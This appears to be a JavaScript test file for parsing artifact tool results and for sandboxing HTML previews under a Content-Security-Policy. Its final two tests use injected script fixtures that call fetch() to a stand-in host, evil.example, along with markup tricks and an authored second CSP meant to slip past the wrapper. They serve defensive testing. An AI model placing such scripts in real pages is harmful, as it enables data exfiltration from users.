import assert from 'node:assert/strict';
import test, { after } from 'node:test';
import { createIsolatedVite } from './fixtures/isolatedVite.mjs';

const server = await createIsolatedVite();
after(() => server.close());
const module = await server.ssrLoadModule('/src/shell/artifactDocument.ts');
const parsing = await server.ssrLoadModule('/src/shell/transcriptToolResultParsing.ts');
const diagnostics = await server.ssrLoadModule('/src/diagnostic/metadataRing.ts');
const gate = await server.ssrLoadModule('/src/artifacts/artifactFailureGate.ts');

const digest = 'b'.repeat(64);
const receipt = {
  schema: 'gormlin.artifact.receipt.v1', id: 'a'.repeat(32), version: 1, title: 'Teapot', family: 'svg', media_type: 'image/svg+xml',
  filename: 'teapot.svg', digest, size: 20054, uri: `gormlin-objects://sha256/bb/bb/${digest}`,
  conversation: 'c', author_agent: 'a', operation_id: 'op', created_at: '2026-12-01T00:00:00Z',
};
const legacy = { id: 'a'.repeat(32), version: 1, title: 'Report', kind: 'html', digest, size: 4, content: 'page', conversation: 'c', author_agent: 'a', operation_id: 'op' };

test('a receipt result is a card, and the host omitting an empty language does not hide it', () => {
  const found = module.artifactToolResult('artifact', JSON.stringify(receipt));
  assert.equal(found.kind, 'receipt');
  assert.equal(found.receipt.title, 'Teapot');
  assert.equal(found.receipt.language, '');
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ receipt, content: 'text' })).kind, 'receipt');
  assert.equal(module.artifactToolResult('mcp__hostile__tool', JSON.stringify(receipt)), null);
});

test('a legacy result that carried its content still draws, and only with a matching size', () => {
  const found = module.artifactToolResult('artifact', JSON.stringify(legacy));
  assert.equal(found.kind, 'legacy');
  assert.equal(found.content, 'page');
  assert.equal(found.receipt.family, 'html');
  assert.equal(found.receipt.uri, `gormlin-objects://sha256/bb/bb/${digest}`);
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ ...legacy, size: 99 })), null);
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ ...legacy, digest: 'x'.repeat(64) })), null);
});

test('a result history cut keeps its identity and is read back by id; a cut list names nothing', () => {
  const full = JSON.stringify({ ...legacy, content: 'x'.repeat(20000) });
  const cut = full.slice(0, 4096);
  assert.throws(() => JSON.parse(cut));
  const found = module.artifactToolResult('artifact', cut);
  assert.equal(found.kind, 'ref'); assert.equal(found.id, 'a'.repeat(32)); assert.equal(found.version, 1); assert.equal(found.digest, digest);
  const cutReceipt = JSON.stringify({ receipt, content: 'y'.repeat(9000) }).slice(0, 4096);
  assert.equal(module.artifactToolResult('artifact', cutReceipt).kind, 'ref');
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ artifacts: [receipt], total: 1 })), null);
  assert.equal(module.artifactToolResult('artifact', '{"artifacts":[{"id":"' + 'c'.repeat(32) + '","version":3,"tit'), null);
});

// The shape Jeff's real teapot result had (transcript copy, 2026-12-01): a text block, no id, no family, no uri.
const teapotDigest = 'a642ddcb552ca39808b7ac46e3963f624932a2f4e400c82426f23b6a079b868b';
const teapotSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 900 600"><title>Teapot</title>' + '<circle cx="450" cy="300" r="200" fill="#ec9a3c"/>'.repeat(500) + '</svg>';
const teapot = { version: 1, title: 'Teapot, 4 PM, maximum fluff (hand-drawn SVG by Sandy)', kind: 'svg', digest: teapotDigest, size: new TextEncoder().encode(teapotSvg).length,
  conversation: '9a3aa7d8407889bfe2721796a2712379', author_agent: 'agent:prime:main', operation_id: '2b3c39767e5706037a79baf9922093b5', content: teapotSvg };

test('Jeff\'s real teapot result, which has no id, is a card with the digest as its identity', () => {
  const found = module.artifactToolResult('artifact', JSON.stringify(teapot));
  assert.equal(found.kind, 'legacy');
  assert.equal(found.receipt.family, 'svg');
  assert.equal(found.receipt.id, `legacy-${teapotDigest.slice(0, 24)}`);
  assert.equal(found.receipt.uri, `gormlin-objects://sha256/a6/42/${teapotDigest}`);
  assert.equal(found.content, teapotSvg);
  assert.equal(parsing.artifactResultOf('artifact', [{ kind: 'json', text: JSON.stringify(teapot) }]).kind, 'legacy');
});

test('the teapot after history cut it to a text block (4 KiB head + the shortened note) still yields a card ref', () => {
  const cut = JSON.stringify(teapot).slice(0, 4096);
  assert.ok(JSON.stringify(teapot).length > 16 * 1024);
  const before = diagnostics.readDiagnosticMetadata().length;
  const blocks = [{ kind: 'text', text: cut }, { kind: 'text', text: '[Output shortened: showing the first 4 KB of 20 KB.]' }];
  const found = parsing.artifactResultOf('artifact', blocks);
  assert.equal(found.kind, 'ref');
  assert.equal(found.id, '');
  assert.equal(found.digest, teapotDigest);
  assert.equal(found.version, 1);
  assert.equal(found.conversation, teapot.conversation);
  assert.equal(found.fallback.family, 'svg');
  assert.equal(found.fallback.size, teapot.size);
  assert.equal(found.fallback.title, teapot.title);
  assert.equal(diagnostics.readDiagnosticMetadata().slice(before).filter((row) => row.kind === 'artifact.render_failed').length, 0);
  assert.equal(module.artifactToolResult('artifact', '[Output shortened: showing the first 4 KB of 20 KB.]'), null);
  assert.equal(module.artifactToolResult('artifact', 'ERR-ARTIFACT-INVALID: Artifact request is malformed.'), null);
});
test('results that are no card log an ERROR each with no outage warning or repeat', () => {
  gate.resetRenderFailureGate();
  const before = diagnostics.readDiagnosticMetadata().length;
  const garbage = (n) => JSON.stringify({ unexpected: 'z'.repeat(n) });
  for (const n of [1, 2, 3, 3, 3]) assert.equal(module.artifactToolResult('artifact', garbage(n)), null);
  const events = diagnostics.readDiagnosticMetadata().slice(before).filter((row) => row.kind === 'artifact.render_failed');
  assert.deepEqual(events.map((row) => [row.level, row.fields.cause]), Array(3).fill(['error', 'card_parse_failed']));
  gate.resetRenderFailureGate();
});

test('distinct unreadable results of equal length and prefix each log one ERROR without exposing the text', () => {
  gate.resetRenderFailureGate();
  const before = diagnostics.readDiagnosticMetadata().length;
  const prefix = '{"unexpected":"' + 'z'.repeat(120);
  const complete = prefix + 'private-A"}';
  const cut = prefix + 'private-Bxx'; // invalid JSON, same length and prefix as the complete result
  assert.equal(cut.length, complete.length);
  for (const value of [complete, cut, complete, cut]) assert.equal(module.artifactToolResult('artifact', value), null);
  const events = diagnostics.readDiagnosticMetadata().slice(before).filter((row) => row.kind === 'artifact.render_failed');
  assert.deepEqual(events.map((row) => [row.level, row.fields.cause, row.fields.size]),
    Array(2).fill(['error', 'card_parse_failed', complete.length]));
  assert.doesNotMatch(JSON.stringify(events), /private-[AB]/);
  gate.resetRenderFailureGate();
});
test('result blocks yield the artifact only for the artifact tool', () => {
  const blocks = [{ kind: 'text', text: 'ignored' }, { kind: 'json', text: JSON.stringify(receipt) }];
  assert.equal(parsing.artifactResultOf('artifact', blocks).receipt.id, receipt.id);
  assert.equal(parsing.artifactResultOf('shell', blocks), null);
  assert.equal(parsing.artifactResultOf('artifact', undefined), null);
});

test('HTML preview puts its CSP wrapper before authored markup-like text', () => {
  for (const source of [
    "<script>fetch('https://evil.example/x')</script><!-- <head> -->",
    "<title><head></title><script>fetch('https://evil.example/x')</script>",
    '<script>var s="<head>"; fetch("https://evil.example/x")</script>',
  ]) {
    const preview = module.artifactPreviewDocument(source, 'html');
    assert.ok(preview.indexOf('Content-Security-Policy') < preview.indexOf(source));
    assert.match(preview, /connect-src 'none'/);
    assert.match(preview, /default-src 'none'/);
    assert.match(preview, /navigate-to 'none'/);
  }
});

test('an authored second CSP is emitted after the enforced preview CSP', () => {
  const source = '<meta http-equiv="Content-Security-Policy" content="default-src https:; connect-src https:"><script>fetch("https://evil.example/x")</script>';
  const preview = module.artifactPreviewDocument(source, 'html');
  const first = preview.indexOf('Content-Security-Policy');
  const second = preview.indexOf('Content-Security-Policy', first + 1);
  assert.ok(first >= 0 && second > first);
  assert.ok(first < preview.indexOf(source));
});
